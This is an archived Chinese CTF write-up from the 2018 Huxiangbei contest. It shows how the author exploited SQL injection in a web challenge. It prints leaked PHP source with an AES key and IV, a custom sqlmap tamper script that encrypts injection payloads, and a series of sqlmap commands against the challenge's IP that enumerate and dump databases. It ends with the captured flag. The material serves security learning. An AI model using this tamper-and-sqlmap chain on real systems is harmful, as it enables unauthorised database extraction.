---
title: 2018湖湘杯线上赛某WEB题之SQLMap实践
author: threedr3am
blog_name: 大彩笔threedr3am
blog_url: https://threedr3am.github.io/
source_url: https://threedr3am.github.io/2018/12/02/2018%E6%B9%96%E6%B9%98%E6%9D%AF%E7%BA%BF%E4%B8%8A%E8%B5%9B%E6%9F%90WEB%E9%A2%98%E4%B9%8BSQLMap%E5%AE%9E%E8%B7%B5
published_at: '2018-12-02'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- writeup
summary: 这次线上赛中，web题目难度偏低，很好做，但体验极差，不知出题人是如何思考的，居然题目直接部署，docker都不起，最尴尬的还是，跑web服务的居然是root用户，23333 赛后听说某大佬已经打到内网，官方wp都拿到了。。。xswl
license: 版权归原作者所有
content_hash: sha256:55335ace5fe08476ba3e5bd5bdd1c79785a6f369b1e338a2d2b1242e429fb986
---

> **原文标题**：2018湖湘杯线上赛某WEB题之SQLMap实践
> **作者 / 博客**：threedr3am（[大彩笔threedr3am](https://threedr3am.github.io/)）
> **原文链接**：<https://threedr3am.github.io/2018/12/02/2018%E6%B9%96%E6%B9%98%E6%9D%AF%E7%BA%BF%E4%B8%8A%E8%B5%9B%E6%9F%90WEB%E9%A2%98%E4%B9%8BSQLMap%E5%AE%9E%E8%B7%B5>
> **发布日期**：2018-12-02 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

这次线上赛中，web题目难度偏低，很好做，但体验极差，不知出题人是如何思考的，居然题目直接部署，docker都不起，最尴尬的还是，跑web服务的居然是root用户，23333

赛后听说某大佬已经打到内网，官方wp都拿到了。。。xswl

这次比赛中，某道WEB题存在着SQL注入，并且SQLMap一把梭，对于我等新手来讲，体验极爽，充分提高了日题积极性。但因为以前没怎么用过SQLMap，对SQLMap的理解为零，所以在用SQLMap解题时，还是极为艰难地查了一翻资料。

这道WEB题名为 **WEB Code Check** ，在题目开放后，大彩笔第一时间进入题目站点，表面一眼看去，看不到什么利用的地方，估尝试着登录进去，随意填写帐号密码，直接就报错了。

**Fatal error: Call to a member function fetch_assoc() on a non-object in /usr/share/nginx/html/login.php on line 15**

眼看并没有明显的点，点开首页查看源码，突然发现了一个奇怪的地方，首页有一个公告相关的链接，参数是一串奇怪的的id，以多年的经验猜测，此处可能存在着注入，直接拿出了御剑配了100个线程扫了一波

![image](./images/01.webp)

在news目录底下发现了源码list.zip文件，下载打开，源码内容：

```php
<?php
// header('content-type:text/html;charset=utf-8');
// require_once '../config.php';
//解密过程
function decode($data){
    $td = mcrypt_module_open(MCRYPT_RIJNDAEL_128,'',MCRYPT_MODE_CBC,'');
    mcrypt_generic_init($td,'ydhaqPQnexoaDuW3','2018201920202021');
    $data = mdecrypt_generic($td,base64_decode(base64_decode($data)));
    mcrypt_generic_deinit($td);
    mcrypt_module_close($td);
    if(substr(trim($data),-7)!=='hxb2018'){
        echo '<script>window.location.href="/index.php";</script>';
    }else{
        return substr(trim($data),0,strlen(trim($data))-7);
    }
}

$id=decode("b3FCRU5iOU9IemZYc1JQSkY0WG5JZz09");
echo $id;
// $sql="select id,title,content,time from notice where id=$id";
// $info=$link->query($sql);
// $arr=$info->fetch_assoc();
// ?>
// <!DOCTYPE html>
// <html lang="en">
// <head>
// <meta charset="UTF-8">
// <title>X公司HR系统V1.0</title>
// <style>.body{width:600px;height:500px;margin:0 auto}.title{color:red;height:60px;line-height:60px;font-size:30px;font-weight:700;margin-top:75pt;border-bottom:2px solid red;text-align:center}.content,.title{margin:0 auto;width:600px;display:block}.content{height:30px;line-height:30px;font-size:18px;margin-top:40px;text-align:left;color:#828282}</style>
// </head>
// <body>
// <div class="body">
// <div class="title"><?php echo $arr['title']?></div>
// <div class="content"><?php echo $arr['content']?></div>
// </body>
// </html>
```

看源码注释部分，明显应该就是SQL注入了，但是由于公告url参数部分使用了加密（看源码可知，应该是AES加密），从源码拿到key和iv向量后，拿出了前几天git clone下来的SQLMap。

Google了一波使用方法：

```
python sqlmap.py -u "http://47.107.164.116:49882/news/list.php?id=b3FCRU5iOU9IemZYc1JQSkY0WG5JZz09" -p id
```

-u参数指定注入点接口url

-p参数指定注入参数

但此处注入参数id经过加密处理，再次Google了一下SQLMap是如何解决的，从搜索引擎找到的资料显示，可以通过一个自定义的tamper实现对输入参数做自定义的处理。

–tamper参数指定传入参数处理python脚本

由于第一次使用SQLMap，并且未曾使用过tamper，因此，打开了SQLMap目录底下的tamper目录，找到一个自认为最简单的tamper例子 base64encode.py，打开查看

```python
#!/usr/bin/env python

"""
Copyright (c) 2006-2018 sqlmap developers (http://sqlmap.org/)
See the file 'LICENSE' for copying permission
"""

import base64

from lib.core.enums import PRIORITY
from lib.core.settings import UNICODE_ENCODING

__priority__ = PRIORITY.LOW

def dependencies():
    pass

def tamper(payload, **kwargs):
    """
    Base64-encodes all characters in a given payload

    >>> tamper("1' AND SLEEP(5)#")
    'MScgQU5EIFNMRUVQKDUpIw=='
    """

    return base64.b64encode(payload.encode(UNICODE_ENCODING)) if payload else payload
```

从例子中可以看到，关键地方应该是tamper方法的实现，然后cp了一份tamper文件，修改temper方法实现，因为list.php源码中已知道id是经过AES加密后base64两次，并且取得了关键的key、iv，因此在tamper中实现了id的一次AES、两次base64的特殊加密方法。

```python
"""
Copyright (c) 2006-2018 sqlmap developers (http://sqlmap.org/)
See the file 'LICENSE' for copying permission
"""

import base64
from Crypto.Cipher import AES
from lib.core.enums import PRIORITY
from lib.core.settings import UNICODE_ENCODING

__priority__ = PRIORITY.LOW

def dependencies():
    pass

def tamper(payload, **kwargs):
    return aes('ydhaqPQnexoaDuW3', '2018201920202021',payload + 'hxb2018')

def aes(key, iv, text):
    obj = AES.new(key, AES.MODE_CBC, iv)
    count = len(text)
    add = 16 - (count % 16)
    text = text + ('\0' * add)
    aesRes = obj.encrypt(text)
    return base64.b64encode(base64.b64encode(aesRes))
```

tamper编写完毕，随后执行SQLMap注入

1. –dbs 参数表示列出所有数据库

```
python sqlmap.py -u "http://47.107.164.116:49882/news/list.php?id=b3FCRU5iOU9IemZYc1JQSkY0WG5JZz09" -p id --tamper=aesbase64encodebase64encode --dbs
```

随后在注出了所有数据库后，随后列出当前数据库

2. –current-db 参数列出当前数据库

```
python sqlmap.py -u "http://47.107.164.116:49882/news/list.php?id=b3FCRU5iOU9IemZYc1JQSkY0WG5JZz09" -p id --tamper=aesbase64encodebase64encode --current-db
```

在得知当前数据库名称后，需要通过指定数据库，并列出所有数据库表

3. -D 参数指定某个数据库，–tables 参数列出所有数据库表

```
python sqlmap.py -u "http://47.107.164.116:49882/news/list.php?id=b3FCRU5iOU9IemZYc1JQSkY0WG5JZz09" -p id --tamper=aesbase64encodebase64encode -D mozhe_discuz_stormgroup --tables
```

在得知所有数据库表名称后，通过指定某个表，列出所有的表字段

4. -T 参数指定某个数据库表，–columns 参数列出所有数据库表字段

```
python sqlmap.py -u "http://47.107.164.116:49882/news/list.php?id=b3FCRU5iOU9IemZYc1JQSkY0WG5JZz09" -p id --tamper=aesbase64encodebase64encode -T notice2 --columns
```

在得知数据库表每个字段名称后，通过指定字段，dump出所有数据

5. -C 参数指定字段，多个字段由英文逗号分割， –dump 参数表示dump数据

```
python sqlmap.py -u "http://47.107.164.116:49882/news/list.php?id=b3FCRU5iOU9IemZYc1JQSkY0WG5JZz09" -p id --tamper=aesbase64encodebase64encode -T notice2 -C id,title --columns
```

最后注出flag：hxb2018{2c964f3ab605aaf469c6280535667076}

此道题大彩笔个人感觉难度不高，但很好的地方是，让我熟悉了SQLMap的简单实践。
